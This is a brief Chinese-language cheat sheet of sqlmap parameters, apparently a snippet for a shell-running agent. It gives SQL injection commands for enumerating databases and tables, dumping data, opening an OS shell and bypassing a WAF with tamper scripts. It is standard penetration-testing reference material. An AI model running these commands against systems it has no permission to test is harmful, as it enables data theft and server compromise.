---
tags: web,sqlmap,SQL injection,tool
tools: execute_shell_command
---

# SQLMap 常用参数

sqlmap -u 'http://target/page?id=1' --batch --dbs (枚举数据库). sqlmap -u 'url' --batch -D dbname --tables (枚举表). sqlmap -u 'url' --batch -D dbname -T tablename --dump (获取数据). sqlmap -u 'url' --os-shell (获取系统 shell, 需文件读写权限). sqlmap -r request.txt (从文件读取请求). sqlmap --cookie='x=1' --level=3 --risk=2 (提升检测等级). sqlmap --tamper=space2comment,randomcase (绕过 WAF). sqlmap --dbms=mysql/mssql/oracle (指定数据库类型). sqlmap -u 'url' --batch --current-db (当前数据库).